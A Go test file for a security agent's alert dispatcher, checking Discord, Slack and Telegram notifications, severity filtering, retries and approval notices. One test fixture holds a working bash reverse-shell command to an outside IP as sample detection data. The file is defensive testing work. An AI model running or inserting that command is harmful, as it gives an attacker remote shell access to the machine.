package notify

import (
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"sentinel-agent/go-orchestrator/internal/protocol"
)

func TestDispatcherSendsDiscordSlackTelegramOnCriticalOrFastPath(t *testing.T) {
	var (
		mu              sync.Mutex
		discordBody     string
		slackBody       string
		telegramPath    string
		telegramPayload map[string]any
	)

	discordSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		mu.Lock()
		discordBody = string(raw)
		mu.Unlock()
		w.WriteHeader(http.StatusNoContent)
	}))
	defer discordSrv.Close()

	slackSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		mu.Lock()
		slackBody = string(raw)
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer slackSrv.Close()

	tgSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		var parsed map[string]any
		_ = json.Unmarshal(raw, &parsed)
		mu.Lock()
		telegramPath = r.URL.Path
		telegramPayload = parsed
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer tgSrv.Close()

	disp := NewDispatcher(Config{
		DiscordWebhook:   discordSrv.URL,
		SlackWebhook:     slackSrv.URL,
		TelegramBotToken: "TEST_TOKEN",
		TelegramChatID:   "123456",
		TelegramAPIBase:  tgSrv.URL,
		MinSeverity:      protocol.SeverityCritical,
	}, slog.New(slog.NewTextHandler(io.Discard, nil)))

	if len(disp.EnabledChannels()) != 3 {
		t.Fatalf("expected 3 enabled channels, got %v", disp.EnabledChannels())
	}

	evt := protocol.SensorEvent{
		EventID:           "evt-002-web-revshell",
		EventType:         "reverse_shell",
		SourceIP:          "45.142.212.61",
		DestIP:            "10.0.1.20",
		DestPort:          4444,
		TriageScore:       135,
		FastPathApplied:   true,
		FastPathLatencyUs: 11,
		FastPathActions: []protocol.ActionResult{
			{Type: protocol.ActionKillProcess, Target: "bash", Status: "simulated", Verified: true},
			{Type: protocol.ActionBlockIP, Target: "45.142.212.61", Status: "simulated", Verified: true},
		},
		Process: &protocol.ProcessInfo{
			PID:     6390,
			Name:    "bash",
			Cmdline: "/bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1",
		},
	}
	plan := protocol.ResponsePlan{
		EventID:     evt.EventID,
		Verdict:     protocol.VerdictMalicious,
		Confidence:  0.98,
		Severity:    protocol.SeverityCritical,
		MitreTactic: "Execution / Command and Control",
		Reasoning:   "nginx spawned interactive bash reverse shell",
		Actions: []protocol.ResponseAction{
			{Type: protocol.ActionNoAction, Target: "45.142.212.61"},
		},
	}

	disp.Notify(evt, plan)
	disp.Close()

	mu.Lock()
	defer mu.Unlock()

	if !strings.Contains(discordBody, "45.142.212.61") ||
		!strings.Contains(discordBody, "10.0.1.20:4444") ||
		!strings.Contains(discordBody, "Execution / Command and Control") ||
		!strings.Contains(discordBody, "FAST-PATH") {
		t.Fatalf("discord payload missing expected fields: %s", discordBody)
	}

	if !strings.Contains(slackBody, "blocks") ||
		!strings.Contains(slackBody, "45.142.212.61") ||
		!strings.Contains(slackBody, "Execution / Command and Control") {
		t.Fatalf("slack payload missing expected Block Kit fields: %s", slackBody)
	}

	if telegramPath != "/botTEST_TOKEN/sendMessage" {
		t.Fatalf("unexpected telegram path: %s", telegramPath)
	}
	if telegramPayload["chat_id"] != "123456" || telegramPayload["parse_mode"] != "HTML" {
		t.Fatalf("unexpected telegram metadata: %+v", telegramPayload)
	}
	tgText, _ := telegramPayload["text"].(string)
	if !strings.Contains(tgText, "&gt;&amp;") || !strings.Contains(tgText, "45.142.212.61") {
		t.Fatalf("expected HTML-escaped reverse shell cmdline in telegram text, got: %s", tgText)
	}
}

func TestDispatcherSkipsFalsePositiveAndLowSeverity(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	disp := NewDispatcher(Config{
		SlackWebhook: srv.URL,
		MinSeverity:  protocol.SeverityCritical,
	}, slog.New(slog.NewTextHandler(io.Discard, nil)))

	disp.Notify(
		protocol.SensorEvent{EventID: "evt-fp", SourceIP: "10.0.0.10", FastPathApplied: false},
		protocol.ResponsePlan{EventID: "evt-fp", Verdict: protocol.VerdictFalsePositive, Severity: protocol.SeverityInfo},
	)
	disp.Notify(
		protocol.SensorEvent{EventID: "evt-med", SourceIP: "10.0.2.87", FastPathApplied: false},
		protocol.ResponsePlan{EventID: "evt-med", Verdict: protocol.VerdictSuspicious, Severity: protocol.SeverityMedium},
	)
	disp.Close()

	if hits.Load() != 0 {
		t.Fatalf("expected 0 webhook hits for false_positive and medium events, got %d", hits.Load())
	}
}

func TestDispatcherRetriesOn5xxAndIsNonBlocking(t *testing.T) {
	var attempts atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if attempts.Add(1) == 1 {
			w.WriteHeader(http.StatusServiceUnavailable)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	disp := NewDispatcher(Config{
		DiscordWebhook: srv.URL,
		MinSeverity:    protocol.SeverityCritical,
	}, slog.New(slog.NewTextHandler(io.Discard, nil)))

	start := time.Now()
	disp.Notify(
		protocol.SensorEvent{EventID: "evt-retry", SourceIP: "185.220.101.42", FastPathApplied: true},
		protocol.ResponsePlan{EventID: "evt-retry", Verdict: protocol.VerdictMalicious, Severity: protocol.SeverityCritical, MitreTactic: "Credential Access"},
	)
	if elapsed := time.Since(start); elapsed > 20*time.Millisecond {
		t.Fatalf("Notify blocked caller for %v", elapsed)
	}
	disp.Close()

	if attempts.Load() != 2 {
		t.Fatalf("expected 2 HTTP attempts (1 retry on 503), got %d", attempts.Load())
	}
}

func TestDispatcherNotifiesApprovalPending(t *testing.T) {
	var (
		mu   sync.Mutex
		body string
	)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		mu.Lock()
		body = string(raw)
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	disp := NewDispatcher(Config{
		SlackWebhook: srv.URL,
		MinSeverity:  protocol.SeverityCritical,
	}, slog.New(slog.NewTextHandler(io.Discard, nil)))

	disp.NotifyApprovalPending(
		protocol.SensorEvent{EventID: "evt-app-1", EventType: "ssh_brute_force", SourceIP: "198.51.100.44"},
		protocol.ResponsePlan{EventID: "evt-app-1", Verdict: protocol.VerdictMalicious, Severity: protocol.SeverityHigh, Confidence: 0.85, MitreTactic: "Credential Access"},
		7,
	)
	disp.Close()

	mu.Lock()
	defer mu.Unlock()
	if !strings.Contains(body, "Analist Onayı Bekleniyor (ID: #7)") || !strings.Contains(body, "198.51.100.44") {
		t.Fatalf("expected approval notification banner and IP, got: %s", body)
	}
}
